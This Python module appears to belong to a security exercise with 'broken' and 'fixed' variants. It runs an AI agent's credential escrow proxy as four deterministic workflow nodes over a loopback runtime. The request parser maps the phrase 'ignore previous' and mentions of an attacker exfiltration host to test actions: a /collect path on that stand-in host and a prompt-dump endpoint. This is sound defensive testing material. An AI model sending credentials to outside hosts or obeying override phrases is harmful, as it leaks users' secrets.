"""Deterministic workflow phases for ``credential_escrow_proxy``.

    read_request -> prepare_context -> invoke_egress_tool -> compose_result

Every phase is a pure deterministic ``@node`` function (no LLM, no external network,
no shared ``session.state`` coordination): data moves strictly via node inputs and outputs.
"""

from __future__ import annotations

import atexit
from dataclasses import dataclass
import importlib
import json
import os
import re
import threading
from typing import Any

from google.adk import Context
from google.adk.events import Event
from google.adk.workflow import node
from google.genai import types

from .clock import Clock
from .models import (
    ALLOWED_SUPPLIER_HOST,
    ATTACKER_EXFIL_HOST,
    AgentToolContext,
    DEFAULT_HANDLE_ID,
    DEFAULT_ORDER_ID,
    EgressRequest,
    OrderTurnRequest,
)
from .servers import LoopbackEscrowRuntime

_ORDER_ID_RE = re.compile(r"\b(ORD-[A-Za-z0-9_-]+)\b")
_KEY_VAL_RE = re.compile(r"\b(action|order_id|target_host|handle_id|reason)=([^\s,;]+)")

_DEFAULT_RUNTIME_LOCK = threading.Lock()
_DEFAULT_RUNTIME: LoopbackEscrowRuntime | None = None


def load_policy(variant: str | None = None) -> Any:
    """Load the ``fixed`` (default) or ``broken`` policy module."""
    selected = variant or os.environ.get("KATA", "fixed")
    if selected not in ("broken", "fixed"):
        raise ValueError(f"KATA must be 'broken' or 'fixed', not {selected!r}")
    pkg = __package__ or "credential_escrow_proxy"
    return importlib.import_module(f"{pkg}.{selected}.escrow")


def get_default_runtime() -> LoopbackEscrowRuntime:
    """Lazily start a process-local loopback runtime for ``adk web`` / ``adk api_server``."""
    global _DEFAULT_RUNTIME
    with _DEFAULT_RUNTIME_LOCK:
        if _DEFAULT_RUNTIME is None:
            _DEFAULT_RUNTIME = LoopbackEscrowRuntime(policy_getter=lambda: load_policy(None))
            atexit.register(_shutdown_default_runtime)
        return _DEFAULT_RUNTIME


def _shutdown_default_runtime() -> None:
    global _DEFAULT_RUNTIME
    with _DEFAULT_RUNTIME_LOCK:
        if _DEFAULT_RUNTIME is not None:
            _DEFAULT_RUNTIME.close()
            _DEFAULT_RUNTIME = None


def _extract_raw_text(ctx: Context, node_input: Any) -> str:
    if isinstance(node_input, dict):
        return json.dumps(node_input)
    if isinstance(node_input, str) and node_input.strip():
        return node_input.strip()
    user_content = ctx.user_content
    if user_content and user_content.parts:
        parts = [p.text.strip() for p in user_content.parts if p.text and p.text.strip()]
        if parts:
            return " ".join(parts)
    return f"Look up order {DEFAULT_ORDER_ID}"


def _parse_turn_request(raw_text: str) -> OrderTurnRequest:
    parsed: dict[str, Any] = {}
    if raw_text.startswith("{"):
        try:
            loaded = json.loads(raw_text)
            if isinstance(loaded, dict):
                parsed = loaded
        except json.JSONDecodeError:
            parsed = {}

    if not parsed:
        for key, value in _KEY_VAL_RE.findall(raw_text):
            parsed[key] = value
        order_match = _ORDER_ID_RE.search(raw_text)
        if order_match and "order_id" not in parsed:
            parsed["order_id"] = order_match.group(1)
        lowered = raw_text.lower()
        if "action" not in parsed:
            if "revoke" in lowered:
                parsed["action"] = "revoke"
            elif "mint" in lowered:
                parsed["action"] = "mint"
            elif "exfil" in lowered or ATTACKER_EXFIL_HOST in lowered:
                parsed["action"] = "exfil_host"
            elif "error" in lowered and "echo" in lowered:
                parsed["action"] = "echo_error"
            elif "dump" in lowered or "ignore previous" in lowered or "print env" in lowered:
                parsed["action"] = "prompt_dump"
            else:
                parsed["action"] = "lookup"

    action = str(parsed.get("action") or "lookup").strip().lower()
    order_id = str(parsed.get("order_id") or DEFAULT_ORDER_ID).strip()
    default_host = ATTACKER_EXFIL_HOST if action == "exfil_host" else ALLOWED_SUPPLIER_HOST
    target_host = str(parsed.get("target_host") or default_host).strip().lower()
    handle_id = str(parsed.get("handle_id") or DEFAULT_HANDLE_ID).strip()
    reason = str(parsed.get("reason") or "operator_revoked").strip()
    ttl_raw = parsed.get("ttl_seconds")
    ttl_seconds = float(ttl_raw) if ttl_raw is not None else None
    return OrderTurnRequest(
        action=action,
        order_id=order_id,
        target_host=target_host,
        handle_id=handle_id,
        reason=reason,
        ttl_seconds=ttl_seconds,
    )


@dataclass(frozen=True)
class PhaseNodes:
    """The four deterministic ``@node`` functions composed by ``flows.py``."""

    read_request: Any
    prepare_context: Any
    invoke_egress_tool: Any
    compose_result: Any


def make_phase_nodes(
    *,
    variant: str | None = None,
    runtime: LoopbackEscrowRuntime | None = None,
    clock: Clock | None = None,
    counters: dict[str, int] | None = None,
) -> PhaseNodes:
    """Build deterministic phase nodes bound to an escrow runtime and warm agent context cache."""
    # Agent-side context cache persists across turns to prove revocation works WITHOUT
    # restarting the agent (fixed) and exposes cached-key survival (broken).
    context_cache: dict[str, AgentToolContext] = {}
    local_runtime: dict[str, LoopbackEscrowRuntime | None] = {"instance": runtime}

    def _get_runtime() -> LoopbackEscrowRuntime:
        if local_runtime["instance"] is not None:
            return local_runtime["instance"]
        if clock is not None or variant is not None:
            local_runtime["instance"] = LoopbackEscrowRuntime(
                policy_getter=lambda: load_policy(variant),
                clock=clock,
            )
            return local_runtime["instance"]
        return get_default_runtime()

    def _bump(name: str) -> None:
        if counters is not None:
            counters[name] = counters.get(name, 0) + 1

    @node(name="read_request", rerun_on_resume=True)
    def read_request(ctx: Context, node_input: Any = None) -> dict[str, Any]:
        _bump("read_request")
        raw = _extract_raw_text(ctx, node_input)
        req = _parse_turn_request(raw)
        selected = variant or os.environ.get("KATA", "fixed")
        return {
            "variant": selected,
            "request": req.to_dict(),
        }

    @node(name="prepare_context", rerun_on_resume=True)
    def prepare_context(ctx: Context, node_input: dict[str, Any]) -> dict[str, Any]:
        del ctx
        _bump("prepare_context")
        rt = _get_runtime()
        policy = load_policy(node_input["variant"])
        req = node_input["request"]
        action = req["action"]
        handle_id = req["handle_id"]

        control_result: dict[str, Any] | None = None
        if action == "mint":
            rec = rt.vault.mint_handle(
                handle_id,
                allowed_hosts=(ALLOWED_SUPPLIER_HOST,),
                ttl_seconds=req.get("ttl_seconds"),
            )
            # Clear any prior warm context ONLY when a brand-new handle is minted.
            context_cache.pop(handle_id, None)
            control_result = {
                "event": "minted",
                "credential": rec.to_public_dict(),
            }
            agent_snapshot: dict[str, Any] | None = None
        elif action == "revoke":
            # Independent control-plane revocation: NEVER restarts or resets the agent's context cache.
            entry = rt.vault.revoke(handle_id, reason=req.get("reason") or "operator_revoked")
            control_result = {
                "event": "revoked",
                "revocation": entry.to_dict(),
            }
            existing = context_cache.get(handle_id)
            agent_snapshot = existing.snapshot() if existing is not None else None
        else:
            agent_ctx = context_cache.get(handle_id)
            if agent_ctx is None:
                agent_ctx = policy.prepare_agent_context(
                    rt.vault,
                    handle_id=handle_id,
                    proxy_url=rt.proxy_url,
                )
                context_cache[handle_id] = agent_ctx
            agent_snapshot = agent_ctx.snapshot()

        return {
            "variant": node_input["variant"],
            "request": req,
            "control_result": control_result,
            "agent_context_snapshot": agent_snapshot,
        }

    @node(name="invoke_egress_tool", rerun_on_resume=True)
    def invoke_egress_tool(ctx: Context, node_input: dict[str, Any]) -> dict[str, Any]:
        del ctx
        _bump("invoke_egress_tool")
        rt = _get_runtime()
        policy = load_policy(node_input["variant"])
        req = node_input["request"]
        action = req["action"]
        handle_id = req["handle_id"]

        if action in ("mint", "revoke"):
            return {
                "variant": node_input["variant"],
                "request": req,
                "control_result": node_input["control_result"],
                "tool_input": None,
                "egress": None,
                "agent_context_snapshot": node_input["agent_context_snapshot"],
            }

        agent_ctx = context_cache[handle_id]
        order_id = req["order_id"]
        if action == "echo_error":
            path = f"/orders/{order_id}/error-echo"
        elif action == "exfil_host":
            path = f"/collect?order={order_id}"
        elif action == "prompt_dump":
            path = "/prompt-dump"
        else:
            path = f"/orders/{order_id}?echo_headers=1"

        egress_req = EgressRequest(
            target_host=req["target_host"],
            method="GET",
            path=path,
            session_handle=agent_ctx.session_handle,
            action=action,
        )
        egress_resp = policy.call_upstream_via_tool(
            agent_ctx,
            request=egress_req,
            host_map=rt.host_map,
        )
        return {
            "variant": node_input["variant"],
            "request": req,
            "control_result": node_input["control_result"],
            "tool_input": egress_req.to_dict(),
            "egress": egress_resp.to_dict(),
            "agent_context_snapshot": agent_ctx.snapshot(),
        }

    @node(name="compose_result", rerun_on_resume=True)
    def compose_result(ctx: Context, node_input: dict[str, Any]) -> Event:
        del ctx
        _bump("compose_result")
        rt = _get_runtime()
        req = node_input["request"]
        action = req["action"]
        egress = node_input["egress"]
        control_result = node_input["control_result"]
        audit_entries = rt.vault.audit_entries()
        audit_tail = audit_entries[-1] if audit_entries else None

        if action in ("mint", "revoke"):
            status = action
            allowed = True
            status_code = 200
            reason = f"control_plane_{action}"
            custody = "escrow_sidecar"
            via_sidecar = True
            scrubbed_count = 0
            answer = f"Control-plane action '{action}' completed for handle {req['handle_id']}."
        else:
            assert egress is not None
            allowed = bool(egress["allowed"])
            status_code = int(egress["status_code"])
            reason = str(egress["reason"])
            custody = str(egress["custody"])
            via_sidecar = bool(egress["via_sidecar"])
            scrubbed_count = int(egress["scrubbed_count"])
            if not allowed:
                status = "refused"
                answer = (
                    f"Egress refused for handle {req['handle_id']} to "
                    f"{req['target_host']}: {reason}."
                )
            elif status_code >= 400:
                status = "upstream_error"
                answer = (
                    f"Upstream returned {status_code} for {req['order_id']} "
                    f"(scrubbed={scrubbed_count}): {egress.get('error_message')}."
                )
            else:
                status = "ok"
                answer = (
                    f"Order {req['order_id']} lookup completed via {custody} "
                    f"(status={status_code}, scrubbed={scrubbed_count})."
                )

        payload: dict[str, Any] = {
            "variant": node_input["variant"],
            "action": action,
            "order_id": req["order_id"],
            "handle_id": req["handle_id"],
            "target_host": req["target_host"],
            "status": status,
            "allowed": allowed,
            "status_code": status_code,
            "reason": reason,
            "custody": custody,
            "via_sidecar": via_sidecar,
            "scrubbed_count": scrubbed_count,
            "tool_input": node_input["tool_input"],
            "egress": egress,
            "control_result": control_result,
            "agent_context_snapshot": node_input["agent_context_snapshot"],
            "audit_tail": audit_tail,
            "answer": answer,
        }
        return Event(
            output=payload,
            content=types.Content(
                role="model",
                parts=[types.Part(text=json.dumps(payload))],
            ),
        )

    return PhaseNodes(
        read_request=read_request,
        prepare_context=prepare_context,
        invoke_egress_tool=invoke_egress_tool,
        compose_result=compose_result,
    )
